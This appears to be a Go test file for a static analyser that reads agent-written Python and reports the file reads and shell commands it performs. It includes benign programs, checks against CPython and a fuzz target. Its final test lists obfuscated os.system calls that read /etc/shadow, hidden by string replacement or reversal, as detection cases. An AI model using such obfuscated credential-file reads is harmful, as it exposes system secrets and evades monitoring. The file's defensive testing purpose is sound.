		"calls":    fill("open('/a')\n", MaxBodyBytes),
		"names":    "x='/a'\n" + fill("x='/a';open(x)\n", MaxBodyBytes-7),
		"blocks":   fill("if y:\n  x='/a'\n  open(x)\n", MaxBodyBytes),
		"concat":   "import os\nos.system(''" + fill("\n'echo 0123456789 '", MaxBodyBytes-32) + ")",
		"lists":    "x=[" + fill("'/a',", MaxBodyBytes/2) + "]\nimport subprocess as s\n" + fill("s.run(x)\n", MaxBodyBytes/4),
		"nested":   nested + "''" + strings.Repeat(")", 300),
		"execs":    "x='" + fill("y=1;", MaxBodyBytes/2) + "'\n" + fill("exec(x)\n", MaxBodyBytes/4),
		"comments": fill("x=(1#\n+#\n2)\n", MaxBodyBytes),
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			if len(code) > MaxBodyBytes {
				t.Fatalf("body of %d bytes", len(code))
			}
			start := time.Now()
			r := extractPython(effects.CodeSource{Code: code}, 10*parseTimeoutMicros)
			t.Logf("%v, %d ops, stop %q", time.Since(start), len(r.Ops), r.Stop)
			if took := time.Since(start); took > 20*time.Second { // the race detector costs about 10x
				t.Errorf("took %v", took)
			}
		})
	}
}

// TestPythonBenign reads programs agents write every day: no alert, and only
// what they really do.
func TestPythonBenign(t *testing.T) {
	checkPythonCases(t, []pyCase{
		{`import json, sys
data = json.load(sys.stdin)
print(json.dumps(data["items"], indent=2))`, nil},
		{`import json
with open("package.json") as f:
    pkg = json.load(f)
print(pkg["version"])`, []string{"read package.json"}},
		{`import ast, pathlib
tree = ast.parse(pathlib.Path("src/app.py").read_text())
print(ast.literal_eval("{'a': 1}"))
for node in ast.walk(tree):
    if isinstance(node, ast.FunctionDef):
        print(node.name)`, []string{"read src/app.py"}},
		{`import re
from dataclasses import dataclass, field

@dataclass(frozen=True)
class Row:
    name: str
    tags: list[str] = field(default_factory=list)

    @property
    def slug(self) -> str:
        return re.compile(r"\W+").sub("-", self.name)

print(Row("a b").slug)`, nil},
		{`import pytest
from app import add

@pytest.fixture
def tmp(tmp_path):
    p = tmp_path / "x.txt"
    p.write_text("1")
    return p

@pytest.mark.parametrize("a,b", [(1, 2), (3, 4)])
def test_add(a, b, tmp):
    assert add(a, b) == a + b, f"{a=}"
    with pytest.raises(ValueError):
        add(None, tmp.read_text())

def test_mode(tmp, mode="r"):
    open(tmp, mode).close()`, nil},
		{`import argparse, csv, os
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("path")
    args = ap.parse_args()
    total = 0
    with open(args.path, newline="") as f:
        for row in csv.DictReader(f):
            total += float(row["n"] or 0)
    print(f"{total:.2f}", os.environ.get("USER", "?"), file=__import_me)
if __name__ == "__main__":
    main()`, nil},
	})
}

// ---- CPython as the oracle ----

const pyOracle = `
import ast, json, sys
def name(f):
    if isinstance(f, ast.Name): return f.id
    if isinstance(f, ast.Attribute): return name(f.value) + "." + f.attr
    return "()"
out = []
for code in json.loads(sys.stdin.buffer.read().decode("utf-8")):
    try:
        tree = ast.parse(code)
    except (SyntaxError, ValueError):
        out.append({"valid": False}); continue
    nodes = list(ast.walk(tree))
    out.append({"valid": True,
        "calls": sorted("%d:%s" % (n.lineno, name(n.func)) for n in nodes if isinstance(n, ast.Call)),
        "names": sorted({n.id for n in nodes if isinstance(n, ast.Name)} | {n.attr for n in nodes if isinstance(n, ast.Attribute)}),
        "value": next((n.value.value if isinstance(n.value.value, str) else n.value.value.decode("latin-1") for n in tree.body[:1]
            if isinstance(n, ast.Expr) and isinstance(n.value, ast.Constant) and isinstance(n.value.value, (str, bytes))), None)})
sys.stdout.buffer.write(json.dumps(out).encode("utf-8"))
`

type pyOracleResult struct {
	Valid bool
	Calls []string
	Names []string
	Value *string
}

func askCPython(t *testing.T, codes []string) []pyOracleResult {
	t.Helper()
	python, err := exec.LookPath("python3")
	if err != nil {
		t.Skip("python3 not on PATH")
	}
	in, err := json.Marshal(codes)
	if err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(python, "-I", "-X", "utf8", "-W", "ignore", "-c", pyOracle)
	cmd.Env = append(os.Environ(), "PYTHONUTF8=1", "PYTHONIOENCODING=utf-8")
	cmd.Stdin = bytes.NewReader(in)
	var stderr bytes.Buffer
	cmd.Stderr = &stderr
	raw, err := cmd.Output()
	if err != nil {
		t.Fatalf("python3: %v\n%s", err, stderr.String())
	}
	var out []pyOracleResult
	if err := json.Unmarshal(raw, &out); err != nil || len(out) != len(codes) {
		t.Fatalf("oracle: %v, %d answers for %d programs", err, len(out), len(codes))
	}
	return out
}

// pyTreeFacts lists the calls and names of code as the reader sees them.
func pyTreeFacts(t *testing.T, code string) (calls, names []string) {
	t.Helper()
	text, _, _ := pyDecode(code, false)
	tree, stop := Parse(LangPython, []byte(text))
	if stop != StopNone {
		t.Fatalf("%q: %q", code, stop)
	}
	defer tree.Release()
	p := &pyProgram{pyReader: &pyReader{}, text: []byte(text), lang: pythonGrammar().lang}
	var name func(n *gotreesitter.Node) string
	name = func(n *gotreesitter.Node) string {
		kids := p.kids(n)
		switch p.typ(n) {
		case "identifier":
			return p.ident(n)
		case "attribute":
			return name(kids[0]) + "." + p.ident(kids[len(kids)-1])
		case "parenthesized_expression":
			return name(kids[1])
		}
		return "()"
	}
	seen := map[string]bool{}
	var walk func(n *gotreesitter.Node)
	walk = func(n *gotreesitter.Node) {
		kids := p.kids(n)
		switch p.typ(n) {
		case "call":
			calls = append(calls, fmt.Sprintf("%d:%s", p.line(n), name(kids[0])))
		case "print_statement": // print >>f, x
			seen["print"] = true
		case "attribute":
			seen[p.ident(kids[len(kids)-1])] = true
		}
		for i, c := range kids {
			if p.typ(c) == "identifier" && (p.typ(n) != "keyword_argument" || i != 0) {
				seen[p.ident(c)] = true
			}
			walk(c)
		}
	}
	walk(tree.RootNode())
	for s := range seen {
		names = append(names, s)
	}
	sort.Strings(calls)
	sort.Strings(names)
	return calls, names
}

func TestPythonAgreesWithCPython(t *testing.T) {
	codes := []string{
		// Valid: the calls and the names must agree too.
		"ｅｘｅｃ(ｘ)",
		"𝔢𝔳𝔞𝔩(𝓍.𝖞)",
		"# hidden\ropen('a')",
		"# hidden\r\nopen('a')\r\r\nf(x)",
		"x = f(a)(b).c[0](d)",
		"(f)(x); (lambda: g(y))()",
		"print((yield))",
		"a = b if c(d) else e(f)",
		"[f(x) for x in g(y) if h(x)]",
		"f(*a, **b)(k=1)",
		"async def f():\n  async with a() as b, c(): await d(b)\n  return [x async for x in e()]",
		"@d(1)\n@e\nclass A(B, metaclass=C()): pass",
		"if (n := f(x)) > 1: pass",
		"match f(x):\n  case {'k': [1, *_]} if g(x): h()\n  case A.B | None: pass",
		"try: pass\nexcept* f(E): pass",
		"with (a() as b, c() as d,): pass",
		"f(a\n  # comment )\n  , b)",
		"x = 1; f(x) ; \\\n  g(x)",
		"print (a), b",
		"print >>f, g(x)",
		"f'{g(x)!r:>{h(y)}}' ''",
		"lambda *a, k=f(x), **b: g(a)",
		"global_ = match = case = type = 1; match(x); type(y); case(z)",
		"if 1:\n\tf(x)\n\tif 2:\n\t\tg(x)",
		"x = '''\nopen(a)\n'''; f(x)",
		"assert f(x), g(y)",
		"del a[f(x)], b.c",
		"exec(x) ; exec (y)",
		"def f(a, /, b: g(x) = h(y), *, c) -> i(z): return j()",
		"x = not f(a) or ~g(b) and -h(c) ** k(d)",
		"",
		// Invalid.
		"print 'x'",
		"exec 'x'",
		"print x",
		"exec x in y",
		"ｉｍｐｏｒｔ os",
		"def f(:",
		"open('a'",
		"if x:\nopen('a')",
		"x = 'abc",
		"x = '''abc",
		"return = 1",
		"f(x))",
		"a b",
		"for x y: pass",
		"import",
		"raise E, 'x'",
		"`x`",
		"x <> y",
		"def f():\nopen('a')",
		"if x:\n  # c\ny",
		"if x: pass\nelse:\ny",
		"try:\n  f()",
		"class A:",
	}
	for i, want := range askCPython(t, codes) {
		r := readPython(effects.CodeSource{Code: codes[i]})
		if r.Complete != want.Valid {
			t.Errorf("%q: complete=%v stop=%q, CPython valid=%v", codes[i], r.Complete, r.Stop, want.Valid)
			continue
		}
		if !want.Valid {
			continue
		}
		calls, names := pyTreeFacts(t, codes[i])
		if !slices.Equal(calls, want.Calls) {
			t.Errorf("%q:\n calls %q\nCPython %q", codes[i], calls, want.Calls)
		}
		for _, name := range want.Names {
			if !slices.Contains(names, name) {
				t.Errorf("%q: CPython sees the name %q, the reader %q", codes[i], name, names)
			}
		}
	}
}

func TestPythonStringsAgreeWithCPython(t *testing.T) {
	codes := []string{
		`'a\tb\\\'\"\a\b\f\v\r\n.'`, `"\x41\101\7\08\377."`, `"\u00e9\U0001F600."`, `"\d\q\ ."`, "'a\\\nb'", "'''a\nb'''",
		`r'\x41\''`, `R"\n"`, `b'\x41\101\xff.'`, `rb'\x41'`, `Br'\n'`, `b'\u0041'`, `u'\x41'`, `'a' "b" r'\c'`, "'a\\\r\nb'", "'''a\r\nb'''",
		`'{{}}'`, `'é'`, `'#' # '`, `""`, `'' 'x' ''`, `"""a"b""c"""`,
	}
	for i, want := range askCPython(t, codes) {
		if !want.Valid || want.Value == nil {
			t.Fatalf("%q is not a string for CPython", codes[i])
		}
		x := &pyReader{deadline: time.Now().Add(time.Minute)}
		text, _, _ := pyDecode(codes[i], false)
		tree, stop := Parse(LangPython, []byte(text))
		if stop != StopNone {
			t.Errorf("%q: %q", codes[i], stop)
			continue
		}
		p := &pyProgram{pyReader: x, text: []byte(text), lang: pythonGrammar().lang}
		v := p.visit(p.named(tree.RootNode())[0], pyCtx{scope: newPyScope(nil, pyModule), block: &pyBlock{}})
		tree.Release()
		got := v.s
		if v.raw { // the oracle prints bytes as latin-1
			runes := make([]rune, len(got))
			for j := range len(got) {
				runes[j] = rune(got[j])
			}
			got = string(runes)
		}
		if v.kind != pyStr || got != *want.Value {
			t.Errorf("%s: kind %d %q, CPython %q", codes[i], v.kind, got, *want.Value)
		}
	}
}

func FuzzPython(f *testing.F) {
	for _, code := range []string{"open('/a')", "x = [1, *y]\nexec(f'{x[0]}')", "@a\nclass b(c): d = lambda e, *f: e", "match a:\n case {**b}: pass",
		"'{}{a}'.format(1, a=2) % ()", "a[1:2:3], a[b, c]", "'\\x4'", "def f(a=1, *b, **c): nonlocal d"} {
		f.Add(code)
	}
	f.Fuzz(func(t *testing.T, code string) {
		r := readPython(effects.CodeSource{Code: code, Home: pyTestHome})
		if r.Stop == effects.CodeStopUnread {
			t.Fatalf("the reader panicked on %q", code)
		}
		if r.Complete != (r.Stop == effects.CodeStopNone) || !r.Complete && len(r.Ops) > 0 {
			t.Fatalf("%q: %+v", code, r)
		}
	})
}

func TestPythonWave4RecallAndBounds(t *testing.T) {
	checkPythonCases(t, []pyCase{
		{"import os\nos.system('cat /etc/shXdow'.replace('X', 'a'))", []string{"shell cat /etc/shadow"}},
		{"import os\nos.system('cat /etc/X/X'.replace('X', 'a', 1))", []string{"shell cat /etc/a/X"}},
		{"import os\nos.system('cat /etc/X/X'.replace('X', 'a', count=1))", []string{"shell cat /etc/a/X"}},
		{"import os\nos.system('cat /etc/shadow'.replace('', 'x'))", nil},
		{"import os\nos.system('wodahs/cte/ tac'[::-1])", []string{"shell cat /etc/shadow"}},
		{"import os\nos.system(b'di'[::-1].decode())", []string{"shell id"}},
		{"open('/aé'[::-1])", []string{"read éa/"}},
		{"import os\nc = 'x'\nc = 'cat /etc/' + 'shadow'\nos.system(c)", []string{"shell cat /etc/shadow"}},
		{"import os\nc = 'x'\nif cond:\n  c = 'cat /etc/shadow'\nos.system(c)", nil},
	})
	// pyHome must never be corrupted by .replace or [::-1].
	for _, code := range []string{
		"import os\np = os.path.expanduser('~')\nopen(p.replace('~', 'x'))",
		"import os\np = os.path.expanduser('~')\nopen(p[::-1])",
	} {
		r := readPython(effects.CodeSource{Code: code})
		if !r.Complete || len(r.Ops) != 0 {
			t.Errorf("pyHome protection failed for %q: %+v", code, r)
		}
	}
	// Pathological .replace expansion must hit CodeStopLimit without OOM.
	bomb := "s = '" + strings.Repeat("a", 8192) + "'\nt = s.replace('a', '" + strings.Repeat("b", 8192) + "')\nopen(t)"
	if r := readPython(effects.CodeSource{Code: bomb}); r.Complete || r.Stop != effects.CodeStopLimit {
		t.Errorf("replace expansion bomb: complete=%v stop=%q, want limit", r.Complete, r.Stop)
	}
}
